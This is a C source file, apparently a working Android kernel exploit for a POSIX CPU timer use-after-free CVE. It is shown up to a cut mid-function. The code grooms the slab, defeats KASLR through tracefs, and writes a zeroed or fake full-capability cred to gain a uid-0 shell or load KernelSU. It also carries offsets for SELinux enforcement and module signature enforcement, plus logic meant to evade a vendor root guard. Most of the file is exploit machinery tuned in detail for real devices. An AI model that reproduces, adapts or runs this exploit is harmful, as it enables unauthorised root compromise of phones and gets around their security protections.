/* SPDX-License-Identifier: MIT
 * Adapted from woshigenm/CVE-2026-98260 (MIT). */

/*
 * CVE-2026-98260 - posix cpu timers: uid-0 shell + KernelSU late-load
 * Kernels: timer/kbuilds/ (indexed by timer/kbuilds.h), picked from uname -r
 * Mitig. : KASLR=on SMEP=on SMAP=on PAN=on; KASAN compiled but disabled
 *
 * The trigger and slab layout are the same; per-build trace call sites, data
 * symbols and BTF offsets live in timer/kbuilds/, and the tracefs event ids
 * are discovered at runtime.
 *
 * Two endgames:
 *
 *   default / shell / verify
 *     One zero write to the child's real cred clears uid/gid.  The child
 *     calls setuid(0) and execs sh -> uid 0 in u:r:shell:s0.  This is a
 *     shell-domain root with only the bounding-set capabilities.
 *
 *   fake
 *     Point task->cred at a fake full-capability cred in the reclaimed
 *     order-1 page, then fix uid/gid.  The child forks a worker; fork's
 *     prepare_creds() normalizes cred/real_cred and allocates a real SELinux
 *     blob.  The worker execs ksud late-load, which resolves the installed
 *     manager's libksud.so and loads the matching android16-6.12 module.
 *     The parent parks with its socket buffers holding the fake cred page.
 *
 * The trigger leaves a stale timerqueue node; every failed plant parks
 * without reaping (a reaped uncontrolled node panics this kernel).  Reboot
 * is the only cleanup.  Event ids and the linear-map base are discovered at
 * runtime; the tracefs metadata files are not readable from the shell domain.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdarg.h>
#ifndef TIMER_NO_ZLIB
#include <zlib.h>
#endif
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>

#include "arm_mode.h"
#include "slide_scan.h"
#include "support/trace_slide.h"
#include "stat_line.h"
#include "handoff_script.h"
#include "kbuilds.h"
#include "profile_fields.h"
#include "profile/json.h"
#include "support/cpu_alloc.h"
#include "support/cpu_facts.h"
#include "support/cpu_pin.h"
#include "vrko/vrko_tag.h"

#define TR "/sys/kernel/tracing"
/* The compiled victim preference, used only when the platform exposes no
 * cpufreq; the layout otherwise takes the fastest verified CPU. */
#define CPU_TRIG 2
/* The per-CPU trace buffers the taxonomy reads (g_rawfd, ensure_raw). */
#define TRACE_CPUS 8
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
/* How many verified repair rounds the fake stage may spend before it settles
 * for an honest failure (child and parent count the same rounds in lock-step). */
#define UID_VERIFY_ROUNDS 6
/* How long a helper waits for the plant's go before giving up.  The normal
 * wait is the parent's capture/arm (tens to hundreds of ms); a helper whose
 * target died pre-go must not spin forever -- it would keep the shared mm and
 * its inherited descriptors (including the leak child's go-pipe write end)
 * alive, leaving the parent's waitpid hanging. */
#define HELPER_WAIT_MS 5000
/* The ordered release's arm/queue waits (timer-core-state-d-hardening-plan
 * §4): one bound for the killable killer's wait for the second-hold stamp,
 * the observer's stamp and queue-entry waits, and the slot-0 helper's wake.
 * The measured d -> h2a is 1-11 us (13T) and 6-783 us (POCO); 50 ms is at
 * least 60x the worst observed. */
#define ARM_WAIT_MS 50
#define ARM_WAIT_NS (ARM_WAIT_MS * 1000000ull)
/* The lockers' mprotect range.  The hold it buys is the trigger's
 * contention, not a correctness constant; 50,000 (195 MB, the PoC's value)
 * was 10-35 ms per hold, and on 6.1 that stretched the plant's kill past the
 * wait window.  Swept 2026-11-29 (external/port/timer-vma-sweep-2026-11-29/):
 * every count from 500 to 50,000 landed on 5.10 core_state, 6.6 killable and
 * 6.1 killable, with the plant's go->zombie falling with the hold.  2,000
 * VMAs (8 MB) keeps a 4x margin over the tested floor.  TIMER_VMA_COUNT
 * overrides it for a sweep on a new kernel. */
#define VMA_COUNT_DEFAULT 2000
static unsigned long g_vma_count = VMA_COUNT_DEFAULT;
#define HELPER_STACK (1 << 20)
#define LOCKERS 3
#define PAGE 4096UL
#define SOCKBUF 8192

/* Per-build values (trace anchors, link-time data symbols, BTF layout, SLUB
 * sizes) live in kbuilds.h and are selected from `uname -r` at startup. */
#define TRIGGER_KILLABLE 1u
#define TRIGGER_CORE_STATE 2u

static const struct kbuild *g_kbuild;
/* The exec trigger: from the profile document (1 or 2); a legacy compiled-in
 * build or a real-only legacy document keeps the signal default. */
static unsigned g_trigger = TRIGGER_KILLABLE;
/* selinux_state field bytes (profile overrides; release defaults). */
static unsigned g_selinux_enforcing_off = 0;
static unsigned g_selinux_initialized_off = 2;

#define STATIC_TIMER_SITE (g_kbuild->static_timer_site)
#define TIMER_SITE_LOW21 (g_kbuild->timer_site_low21)
#define COPY_PROCESS_LOW21 (g_kbuild->copy_process_low21)
#define TIMER_MATCH_MASK 0x1fffffULL
#define SELINUX_STATE_STATIC (g_kbuild->selinux_state)
#define PANIC_ON_WARN_STATIC (g_kbuild->panic_on_warn)
/* kernel.symbols.sig_enforce resolved VA; 0 = absent (skip W1s). */
static unsigned long long g_sig_enforce;
#define SIG_ENFORCE_STATIC (g_sig_enforce)
#define ROOT_USER_STATIC (g_kbuild->root_user)
#define INIT_USER_NS_STATIC (g_kbuild->init_user_ns)
#define INIT_UCOUNTS_STATIC (g_kbuild->init_ucounts)
#define INIT_GROUPS_STATIC (g_kbuild->init_groups)
#define OFF_TASK_CRED (g_kbuild->off_task_cred)
#define CRED_UID_OFF (g_kbuild->cred_uid_off)
#define CRED_REQ (g_kbuild->cred_req)
#define CRED_ALLOC (g_kbuild->cred_alloc)
#define TIMER_ALLOC (g_kbuild->timer_alloc)
#define TASK_ALLOC_BYTES (g_kbuild->task_alloc_bytes)
#define TRIGGER (g_trigger)
/*
 * The dump's size is part of the trigger: its page-cache writes split the
 * freed order-1 block.  The block is freed to the zone's buddy lists, which
 * every CPU shares (order-1 frees bypass the per-CPU page lists), so the
 * crasher's CPU does not isolate it: R3b.1 measured splits in 4 of 5 landed
 * attempts at 64 MiB and 1 of 2 at 16 MiB.  The bound stays the
 * measured-working margin; a series would fix the rate.
 */
#define CORE_LIMIT (16u << 20)

/* Kernel-independent. */
#define FULLCAP 0x1ffffffffffULL
#define SELINUX_SID_KERNEL 1U

/*
 * The fake-cred overlay and the timer node offset.  The compiled values are
 * the 6.12 layout the PoC was written against; a profile document whose
 * block carries the fake group replaces both.  The real path uses only the
 * kbuild's five constants.
 */
static struct cred_layout g_cred = {
    .usage_size = 8,
    .caps_offset = 0x30,
    .caps_count = 5,
    .security_offset = 0x80,
    .user_offset = 0x88,
    .user_ns_offset = 0x90,
    .ucounts_offset = 0x98,
    .group_info_offset = 0xa0,
    .sid_offset = 4,
    .security_blob = 0,
};
static unsigned g_timer_node_off = 0x78;
/* mm_page_alloc record: gfp_flags at 0x18 as an unsigned long on 6.x; the
 * 5.10 event keeps it at 0x14 as an unsigned int.  A profile carries the
 * image's layout; the compiled default is the 6.x one. */
static unsigned g_page_gfp_off = 0x18;
static unsigned g_page_gfp_size = 8;
static const char *g_profile_path;
/* The staged handoff target list, one `kind|package|source|kmi` line each;
 * NULL on a probe or when the service supplied none (fails closed). */
static const char *g_handoff_targets_path;
#define HANDOFF_SCRIPT_PATH "/data/local/tmp/ksu_stage.sh"
#define HANDOFF_MAX_TARGETS 16
#define HANDOFF_TARGET_MAX 1200

#define CHILD_HELLO 0x52445931
struct child_hello { int magic; int cpu; int ok; };
#define CHILD_MAGIC 0x50474552

struct child_report
{
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
};

static _Atomic int g_go, g_stop, g_locker_started;
static _Atomic int g_exec_tid, g_target_tgid, g_crash_now;
static void *g_frag_base;
static size_t g_frag_len;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
/* R3b.2: the exec thread writes one byte here immediately before execve; the
 * parent starts the early spray on it (child -> parent pipe). */
static int g_arm_r = -1, g_arm_w = -1;
static int g_timer_go_r = -1, g_timer_go_w = -1;
/* R3b.10 boundary: the trigger window carries no usermode syscall.  The kill
 * thread records the zap/SIGKILL in memory; the parent logs it at the
 * verdict.  The crasher's "armed" line is behind TIMER_CRASH_LOG (diagnostic
 * only: its fsync was the lost landing, timer-quiet-logging-2026-11-21). */
static volatile int g_dump_kill_seen = -1, g_dump_kill_pid;
/*
 * The 5.10 writer gate (TIMER_GATE=1, experiment).  A CLONE_VM helper holds
 * the fragmented range's mmap write lock with one long mprotect while the
 * crasher's coredump write request queues behind it.  The exec thread waits
 * until the crasher is seen blocked (D) on that lock before it execve's, so
 * exec_mmap's read lock queues behind a writer and the zap's core_state is
 * necessarily observed.  Without the gate the exec's read can win a free
 * lock (the R3b.3 CLD_EXITED runs) or the zap can beat de_thread (-EAGAIN).
 */
static int g_gate_env;
static _Atomic int g_gate_go, g_gate_in, g_gate_hold_us, g_crasher_pid;
static _Atomic int g_sentinel_pid;
/* g_crashing is the crasher's userspace handshake: set after it is
 * scheduled (post g_crash_now) and immediately before the fault.  The exec
 * waits for it instead of guessing a head-start duration. */
static _Atomic int g_crashing;
struct plant_ids
{
    int tid, crasher, sentinel, cpu, crasher_cpu;
    int locker0; /* the slot-0 locker (the second hold's issuer in d mode) */
};
/* The current plant's slot-0 helper pid (target side) and the plant's
 * generation, shared with the CLONE_VM helpers (set by run_target before
 * they are spawned). */
static _Atomic int g_locker0_pid;
static _Atomic unsigned g_my_gen;
/* TIMER_SPRAY_IDLE=1: the spray threads sleep instead of sched_yield in the
 * pre-burst wait, keeping the victim CPU free through the trigger. */
static int g_spray_idle;
/* TIMER_LEADER_AWAY=1: the target's main thread (the plant leader) spins on
 * sched_yield while de_thread waits to kill it; keep it off the victim CPU
 * so only the exec thread and the crasher compete there. */
static int g_leader_away;
/* TIMER_KILL_DUMP=1: a sentinel's pending SIGKILL marks the coredump's zap;
 * the parent then SIGKILLs the dumper.  The dump's page-cache allocations are
 * the post-free splitter of the victim slab; the slab frees (exit_itimers)
 * before the dumper finishes, so aborting the dump after the zap removes every
 * allocation that can take the block.  dump_interrupted() aborts on a fatal
 * signal; the free is >=155 ms after the zap, so a 200us poll is ample. */
static int g_kill_dump;
/* Per-stage plant attempts for the way-2 chain.  The 5.10 landing is ~56 %,
 * so three attempts leave an ~8.5 % miss per stage and ~30 % per chain;
 * eight leaves <0.2 % per stage.  Env TIMER_STAGE_ATTEMPTS overrides. */
static int g_stage_attempts = 8;
/*
 * The fake-cred install's
 * rb-erase collateral writes the write-target's low word into cred->uid, and
 * on 6.6 the one blind zero write meant to repair it is a coin flip (the same
 * plant that the SELinux byte's readback shows missing).  A dirty uid cannot
 * run the stage: the exec keeps euid=0 but the process loses the credential's
 * authority (measured: every write denied, sgpatch rc=1).  The child cannot
 * repair itself — setresuid puts the old fake cred, and __put_cred frees that
 * page into cred_jar (it panicked the CN unit, 2026-11-29) — so the repair is
 * retried from the parent:
 *   TIMER_UID_FIX_TRIES=N  repeat the uid repair N times (default 1)
 *   TIMER_SKIP_UID_FIX=1   skip the repair entirely (diagnostic: dirty uid)
 */
/*
 * Runtime CPU layout (R3b.1).  The victim's CPU carries the target, its
 * exec thread, the core_state crasher (the R3 choreography measures: the
 * crash must beat de_thread's zap of the thread group) and a reclaim spray
 * thread; it is the fastest verified CPU, per the GhostLock rule.  The tool's
 * own trace scanning is a bulk kernel writer and sits on the fastest
 * remaining verified CPU.  The layout is derived at startup from the affinity
 * mask and verified by the sched_setaffinity read-back: a CPU can be online
 * and still refuse a task (the vendor WALT core_ctl keeps cluster CPUs out
 * of the active mask), and an unchecked pin is how that class slipped before.
 */
struct cpu_layout
{
    int victim, log;
    int locker[LOCKERS];
    int n_locker;
    int spray[TRACE_CPUS];
    int n_spray;
};
static struct cpu_layout g_cpus = {CPU_TRIG, CPU_TRIG, {1, 3, 3}, LOCKERS,
                                   {CPU_TRIG}, 1};
/* Verified CPUs, ascending; and the `cpu <n>` diagnostic override (-1:none). */
static int g_avail[TRACE_CPUS], g_n_avail;
/* The rendezvous gate and the crasher get CPUs of their own: the gate must
 * not be starved by the main target's spin on locker[0], and the crash must
 * happen while the exec is still in de_thread. */
static int g_gate_cpu = -1, g_crash_cpu = -1;
static int g_wake_cpu = -1;
/* Gate VMA count.  The hold is the fragmented mprotect walk, and its floor
 * must cover the exec side's queueing and the parent observer's sampling:
 * the core_state default was widened from 50,000 to 60,000 (matching the
 * killable value) because the first hold is the pre-exchange 'D' window
 * (timer-core-state-d-hardening-plan.md §4 Change 4).  The count shrinks on
 * mmap failure because the tool cannot read vm.max_map_count (denied to its
 * uid). */
#define GATE_VMAS_DEFAULT 60000u
/* The killable ordered release's first hold must cover the exec's arm->execve
 * path, so its default is the 60,000 bound; the measured margins are in
 * external/port/timer-killable-order-2026-12-12/README.md. */
#define KILLABLE_GATE_VMAS 60000u
#define GATE_VMAS_FLOOR 4000u
static unsigned g_gate_vmas = GATE_VMAS_DEFAULT;
static unsigned g_gate_vmas_used;
/* In-run measurement: one shared page created by the parent before the plant
 * fork.  Every field is a plain store or a vDSO clock read; nothing here is a
 * syscall in the window. */
struct plant_stage
{
    _Atomic unsigned stage, err, timeout;
    _Atomic unsigned long long t[6]; /* core_state: 1 gate-in, 2 crash
                                      * released, 3 crasher seen; killable:
                                      * 1 ack, 2 timers done, 3 lockers
                                      * started; both: 4 entering execve,
                                      * 5 execve returned */
    _Atomic unsigned long long t_crash_flag, t_crash_fault;
    /* The killable killer: the old exec tid's vanish (the ESRCH observation)
     * and the group-SIGKILL dispatch, plus its result.  tg->kill is the
     * killer's own dispatch delay; t4->tg is the old leader's exit wait on
     * the lockers (the exec's window), which the old kd conflated. */
    _Atomic unsigned long long t_tid_gone, t_kill;
    _Atomic int kill_ret, kill_errno;
    /* The killable lockers' last hold per slot.  `in` is stored before the
     * mprotect (which takes the mmap write lock) and `out` after it; `n`
     * counts the holds.  in > out means that hold was still in flight when
     * the parent read the slot after the reap.  With t_kill this says
     * whether any locker held the lock when the group SIGKILL went out, and
     * the gap (kill - out) when one did not -- the hold-continuity question
     * the old kd could not answer. */
    struct
    {
        _Atomic unsigned long long in, out;
        _Atomic unsigned n;
    } hold[LOCKERS];
    _Atomic unsigned long long gate_hold_us;
    _Atomic unsigned gate_vmas;
    /* Ordered release (core_state, gate on): the second hold's timeline, the
     * parent's two observations of the old main thread, and the two handshakes
     * between them.  All times are CLOCK_MONOTONIC ns; the parent's reads are
     * outside the critical window by construction (a different process). */
    _Atomic unsigned long long t_h1_end;   /* gate: first hold returned */
    _Atomic unsigned long long t_h2_arm;   /* gate: second hold requested */
    _Atomic unsigned long long t_h2_queued; /* parent: slot-0 helper seen D */
    _Atomic int h2_queued_wchan_ok;        /* parent: the queue-entry wchan */
    char h2_queued_wchan[24];
    _Atomic unsigned long long t_h2_end;   /* gate: second hold returned */
    _Atomic unsigned long long h2_hold_us; /* gate: second hold duration */
    /* Per-plant generation (timer-core-state-d-hardening-plan §3): set by the
     * parent after the per-plant memset; a helper from an older plant sees a
     * mismatch and exits without touching this page. */
    _Atomic unsigned gen;
    _Atomic unsigned long long t_leader_d; /* parent: old main thread 'D' */
    _Atomic unsigned long long t_leader_run; /* parent: old main thread left D */
    _Atomic unsigned long long t_leader_gone; /* parent: takeover comm seen */
    /* Parent: the takeover's first 'D' after the pid exchange -- its
     * mmap_read_lock_killable on the old mm waiting on the lock.  Absent within
     * the observation window = the read was granted and the exec passed: the
     * per-plant verdict the QEMU rwsem probe gives, readable on the device. */
    _Atomic unsigned long long t_exec_d;
    /* Observer histogram (TIMER_OBS_HIST=1): what the parent actually saw of
     * the tgid's state, so a plant where the arm missed the first hold can be
     * classified from one run.  The observer takes its own /proc/<T>/stat
     * sample before the arm block (which keeps its own read), phase-labels it
     * with its own /proc/<T>/comm read, records the letter transitions in
     * time order and the wchan of the first 'D' in each phase.  The observer
     * is the parent -- a different process from the carriers -- so none of
     * these reads is in the critical window.  Written by the observer, read
     * by the parent after pthread_join. */
    _Atomic int obs_hist;            /* the histogram was enabled */
    _Atomic unsigned obs_n;          /* state samples */
    _Atomic unsigned long long obs_t_first, obs_t_last, obs_max_gap;
    /* [phase][letter]: R, S, D, Z/X, vanished (0), other. */
    _Atomic unsigned obs_cnt[2][6];
    _Atomic unsigned long long obs_first_d[2], obs_last_d[2];
    /* [phase][first/last]: utime+stime ticks.  An 'R' timeline with a positive
     * delta ran in the window (the read was granted); a flat one was merely
     * runnable (starved). */
    _Atomic unsigned long long obs_cpu[2][2];
    _Atomic unsigned obs_ntr, obs_tr_overflow;
    struct { unsigned long long t; unsigned char c; } obs_tr[32];
    _Atomic int obs_wchan_ok[2];     /* [phase]: a wchan string was stored */
    char obs_wchan[2][24];
    /* The second post-exchange D streak.  The arm fires on the first post
     * streak, so this one is the candidate exec read (ed): its wchan decides
     * whether the read is really queued (exec_mmap) or the arm fired on some
     * other wait. */
    _Atomic unsigned long long obs_post2_d;
    _Atomic unsigned obs_post_streaks;
    _Atomic int obs_post2_wchan_ok;
    char obs_post2_wchan[24];
    _Atomic int h2_go;     /* parent -> gate: the leader was seen blocked */
    _Atomic int sched_err; /* ordered-release failure code (0 = none) */
    /* The arm verdict's explicit facts (timer/arm_mode.h): the observer's
     * phase of the first 'D', the killer's reason, and whether the second
     * hold was requested.  The parent reads them for the plant outcome; no
     * decision compares timestamps. */
    _Atomic int d_phase;
    _Atomic int kill_reason;
    _Atomic int arm_stamped;
    /* The exit-work lever's prep, done by the old main thread before the
     * parent releases the plant: unshare(CLONE_FILES) plus the opened
     * descriptors whose exit-time close delays Z. */
    _Atomic int prep_done;
    _Atomic int prep_nfiles;
    _Atomic int prep_unshared;
};
static struct plant_stage *g_stage_page;
/* The parent's monotonic per-plant generation (never 0, never reused). */
static unsigned g_plant_gen;
/* The helper-side generation check: a helper spawned for an older plant must
 * not act on the next plant's shared page (g_my_gen is set by run_target
 * before the helper is spawned; the helpers share it by CLONE_VM). */
static int plant_gen_ok(unsigned my_gen)
{
    if (!g_stage_page)
        return 1;
    return atomic_load(&g_stage_page->gen) == my_gen;
}

/* Ordered-release schedule (timer-core-state-ordered-release-plan.md).  The
 * second hold is the one that keeps the crash's write behind the old main
 * thread's read and ahead of the takeover's next read.  In d mode the parent's
 * 'D' observation arms the transition, so a plant where the leader was not
 * queued on the first hold fails closed instead of racing; in h1 mode (the
 * killable fallback, timer-h1-arm-plan.md) the first hold's return arms it. */
#define SCHED_ERR_NO_D 1  /* the leader was never seen blocked on hold 1 */
#define SCHED_ERR_NO_H2 2 /* the second hold never reached the gate */
#define SCHED_ERR_H2_NOT_QUEUED 3 /* the second hold's writer never showed D */
#define SCHED_ERR_LATE_ARM 4      /* t_h2_arm after t_h1_end: hold released */
static int g_order;
/* TIMER_ORDER=0 selects the old single-hold shape while keeping the gate on:
 * a bring-up control for the device series, never set by the app. */
static int g_order_env = 1;
/* The ordered release's arm event (docs/analysis/timer-h1-arm-plan.md).  The
 * default is the h1 arm: the gate thread issues the second hold on the first
 * hold's return, with no sampled observation.  The d arm (the parent's
 * leader-'D' observation) remains selectable for the A/B (TIMER_ARM=d or the
 * timer.arm_d marker) and is the retry only when an h1 plant failed on the
 * arm side while a pre-exchange 'D' was actually observed (timer_arm_next). */
static int g_arm_mode = TIMER_ARM_H1;
static int g_arm_env_loaded;
/* TIMER_OBS_NO_D (diagnostic): the observer pretends the leader never shows
 * 'D', so the d arm fails exactly as a no-queue kernel's would and the h1
 * escalation can be exercised on a rig where D exists.  Never app-set. */
static int g_obs_no_d;
/* TIMER_OBS_POST (diagnostic): the observer treats every first 'D' as
 * post-exchange, so the killable d arm refuses to arm (h2_go stays clear)
 * and the plant fails closed and escalates to h1.  Exercises the phase
 * refusal on a rig whose real first 'D' is pre-exchange.  Never app-set. */
static int g_obs_post;
/* B: the minimum margin the second hold must leave after the leader is gone
 * (a checker threshold; the release itself is the mprotect return).  There is
 * no A: the crash is released as soon as the second hold is armed, and the
 * guard against it overtaking that hold is the coredump pre-wait itself
 * (measured 0.4-2 ms, far longer than the gate's store-to-mprotect gap). */
static unsigned long long g_order_wait_b_ns = 2000000ull;  /* 2 ms */
#define ORDER_B_MAX_NS 50000000ull
/* The exit-work lever (timer-core-state-ordered-release-plan.md §7): the old
 * main thread takes a private file table after the exec thread exists and
 * opens this many descriptors; its exit_files closes them before exit_notify,
 * delaying Z so the crash's write is queued before the takeover's read.  On
 * the diting's little cluster the close costs ~1 us/fd, so the default is
 * ~5.4 ms; the bound keeps base Z + D + B inside the gate's S0 hold. */
#define EXIT_FILES_DEFAULT 6000
/* The killable lever's measured pad: it doubles the leader's post-read exit
 * delay (50-95 ms on the POCO) while its second hold covers 0.37-1.18 s. */
#define KILLABLE_EXIT_FILES 13000
#define EXIT_FILES_MAX 13000
static int g_exit_files = EXIT_FILES_DEFAULT;
/* 1 = the lever is fixed (manual profile value or diagnostic env); the
 * timing verifier then never retunes it. 0 = auto: compiled per-trigger
 * default and the in-run retune (timer-timing-verifier-plan.md §3.4). */
static int g_exit_fixed;
static int g_exit_files_inited;
static int g_retune_count;
static int g_timing_terminal_logged;
/* Verdict on stderr (--verdict-stderr, set by the app service): one record at
 * the terminal point; a missing reader or a failed write is ignored. */
static int g_verdict_stderr;


static unsigned long long now_ns(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (unsigned long long)ts.tv_sec * 1000000000ull +
           (unsigned long long)ts.tv_nsec;
}

static void stage_mark(unsigned n)
{
    if (!g_stage_page)
        return;
    atomic_store(&g_stage_page->t[n], now_ns());
    atomic_store(&g_stage_page->stage, n);
}
/* CPU-only preemption margin after the crasher's g_crashing flag: covers the
 * crasher being preempted between the store and its fault.  The event itself
 * is the flag, not a duration. */
static unsigned long g_gate_spin = 50000;
/* The bound on the exec's wait for g_crashing: a starved crasher must not
 * hang the plant (the plant then degrades to the old unbounded-order case and
 * is retried). */
static unsigned long g_crash_wait = 50000000;
static void *g_gate_base;
static size_t g_gate_len;
static int g_victim_pref = -1;
static unsigned long long g_base;
static unsigned long long g_slide;
/* Low 21 bits of the boot slide; 0 until the calibration bootstrap finds a
 * physically misaligned load (docs/analysis/timer-runtime-slide-plan.md). */
static unsigned long long g_slide_low21;

/* A static call-site low21 as it appears in this boot's trace records: the
 * arm64 slide (KASLR offset | physical load misalignment) shifts the low 21
 * bits by slide & 0x1fffff (zero on a 2 MiB-aligned load, the default). */
static unsigned long long expected_low21(unsigned long long static_low21)
{
    return (static_low21 + g_slide_low21) & TIMER_MATCH_MASK;
}
static int g_held;
static int g_fake_stage;
static unsigned long long g_child_task;
/* The vr.ko tag-clear choice (--vr-tag-clear, else GHOSTLOCK_VRKO_TAG_CLEAR). */
static int g_vrko_mode = VRKO_MODE_AUTO;
static unsigned g_t_page_alloc, g_t_page_free;

/* --- spin wake (vendor root-guard evasion) ---------------------------------
 * The leak child's cred is planted while it waits for the go.  Blocked in
 * read(3), that transition straddles a syscall, and a vendor guard that
 * compares credentials at syscall entry/exit (OPlus SecureGuard) kills the
 * child at the read's exit.  With TIMER_SPIN_WAKE (default on) the child
 * waits in a shared page instead: it re-pins off the trigger's CPUs, writes
 * the hello, publishes ready, and spins in user space with no syscall across
 * the write; the parent releases it after the plant.  TIMER_SPIN_WAKE=0
 * restores the pipe wake (A/B). */
static int g_spin_wake = 1;
static volatile unsigned *g_wake_page;
static int g_wake_fd = -1;
#define WAKE_READY 0
#define WAKE_GO 1
#define WAKE_CPU 2

static int wake_create(void)
{
    char path[64];
    int fd;

#ifdef SYS_memfd_create
    fd = (int)syscall(SYS_memfd_create, "ghostlock-timer-wake", 0);
#else
    fd = (int)syscall(279, "ghostlock-timer-wake", 0);
#endif
    if (fd < 0)
    {
        snprintf(path, sizeof path, "/data/local/tmp/.gl-wake-%d", (int)getpid());
        fd = open(path, O_RDWR | O_CREAT | O_EXCL, 0600);
        if (fd >= 0)
            (void)unlink(path);
    }
    if (fd >= 0 && ftruncate(fd, 4096))
    {
        close(fd);
        fd = -1;
    }
    return fd;
}

/* A verified CPU outside the trigger roles: the crasher and the exec share the
 * victim CPU and the lockers use their own, so a spinner there would compete
 * with the landing.  The log CPU is the fallback. */
static int wake_cpu(void)
{
    return g_wake_cpu >= 0 ? g_wake_cpu : g_cpus.log;
}


static void logf(const char *fmt, ...);
static void report_verdict(int code);
static int task_state(int pid);

static void slab_usage(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];

    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

static void logf(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    (void)fsync(STDOUT_FILENO);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    int r = write(fd, s, strlen(s));
    int e = r < 0 ? errno : 0;
    close(fd);
    if (r < 0)
    {
        errno = e;
        return -1;
    }
    return 0;
}
/* One exact pin through the shared core (support/cpu_pin.h): a single-CPU set
 * whose read-back must be exactly that CPU. The timer keeps its own log text. */
static int pin_cpu(int cpu, const char *who)
{
    struct cpu_pin_result r;

    if (cpu < 0 || cpu >= CPU_SETSIZE)
        return -1;
    r = cpu_pin_exact(cpu);
    if (!r.set_ok)
    {
        logf("[cpu] %s: cpu%d refused (%s)\n", who, cpu, strerror(r.error));
        return -1;
    }
    if (!r.exact)
    {
        logf("[cpu] %s: cpu%d missing from the read-back\n", who, cpu);
        return -1;
    }
    return 0;
}
/* Pin to `pref`; on refusal take any verified CPU.  The role's preference is
 * best-effort; the refusal is logged either way. */
static int pin_role(int pref, const char *who)
{
    if (!pin_cpu(pref, who))
        return 0;
    for (int i = 0; i < g_n_avail; i++)
        if (g_avail[i] != pref && !pin_cpu(g_avail[i], who))
        {
            logf("[cpu] %s: moved from cpu%d to cpu%d\n", who, pref,
                 g_avail[i]);
            return 0;
        }
    logf("[cpu] %s: no verified CPU accepted\n", who);
    return -1;
}

/* --- the allocation facts and the plan (2026-12-07) -----------------------
 * gather_facts(): the shared syscall/sysfs gatherer (support/cpu_facts.h)
 * fills the facts; the pure allocator is support/cpu_alloc.h.  pin_request() applies a plan CPU and falls back through the
 * allocator's ranked selection when the pin is refused.  The normative
 * description is docs/analysis/timer-cpu-allocation-spec.md.
 */
static struct cpu_fact g_facts[CPU_ALLOC_MAX_CPUS];
static int g_n_facts;
static struct cpu_status g_status;
static struct pinning_layout g_layout;
static int g_exec_cpu = -1;
static _Atomic int g_crasher_cpu = -1;
static _Atomic int g_layout_err;

static void layout_fail(const char *fmt, ...) __attribute__((noreturn));

static void layout_fail(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    (void)fsync(STDOUT_FILENO);
    report_verdict(4);
    _exit(4);
}

/* The target-side helper failure: a CLONE_VM helper exiting alone would hang
 * the exec's waits, so it publishes the error in the shared mm and exits; the
 * exec aborts and the parent sees the ids pipe close. */
static void target_layout_err(const char *fmt, ...) __attribute__((noreturn));

static void target_layout_err(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    (void)fsync(STDOUT_FILENO);
    atomic_store(&g_layout_err, 1);
    report_verdict(4);
    _exit(4);
}

/* The shared facts/census gatherer (support/cpu_facts.h): the same 16 exact-
 * pin rounds and core_ctl reads the compat carrier now uses, from one home. */
static void gather_facts(void)
{
    g_n_facts = cpu_facts_gather(g_facts, CPU_ALLOC_MAX_CPUS,
                                 CPU_FACTS_ALLOWED_MASK,
                                 CPU_FACTS_CENSUS_ROUNDS,
                                 CPU_FACTS_CENSUS_GAP_US);
}

static unsigned long fact_freq(int cpu)
{
    for (int i = 0; i < g_n_facts; i++)
        if (g_facts[i].cpu == cpu)
            return g_facts[i].freq;
    return 0;
}

/* The planned/actual masks are CPU sets; the timer's callers sometimes need
 * the list form (the locker slots, the leak mask, the spray). */
static int mask_list(unsigned m, int *out, int max)
{
    int n = 0;

    for (int i = 0; i < CPU_ALLOC_MAX_CPUS && n < max; i++)
        if (m & (1u << i))
            out[n++] = i;
    return n;
}

/* Pin a request at a specific CPU.  On refusal (or a co-residency conflict)
 * walk the request's ranked fallback: the conflicting requests' planned and
 * actual CPUs and the refused one are excluded; the last resort is the
 * request's may_share partner (the logger).  Returns the landed CPU or the
 * request's failure code. */
static int pin_at(int req, int cpu, const char *who)
{
    int fb;
    int rc;

    if (req < 0)
        return CPU_ALLOC_E_REQUEST;
    if (cpu >= 0 && !pin_cpu(cpu, who))
    {
        rc = pinning_pin(&g_layout, &g_status, req, cpu);
        if (rc == CPU_ALLOC_OK)
            return cpu;
        logf("[cpu] %s: cpu%d conflicts with a held request (%s)\n", who, cpu,
             cpu_alloc_status_name(rc));
    }
    fb = pinning_fallback(&g_layout, &g_status, req, cpu);
    if (fb < 0)
    {
        logf("[-] layout: %s: no fallback (%s)\n", who,
             cpu_alloc_status_name(fb));
        return fb;
    }
    if (pin_cpu(fb, who))
        return -1;
    if (pinning_pin(&g_layout, &g_status, req, fb) != CPU_ALLOC_OK)
        return CPU_ALLOC_E_NO_CPU;
    {
        int sh = pinning_shared_with(&g_layout, req);

        if (sh >= 0)
            logf("[cpu] %s shares cpu%d with %s\n", who, fb,
                 g_layout.req[sh].name);
    }
    return fb;
}

static int pin_request(int req, const char *who)
{
    if (req < 0)
        return CPU_ALLOC_E_REQUEST;
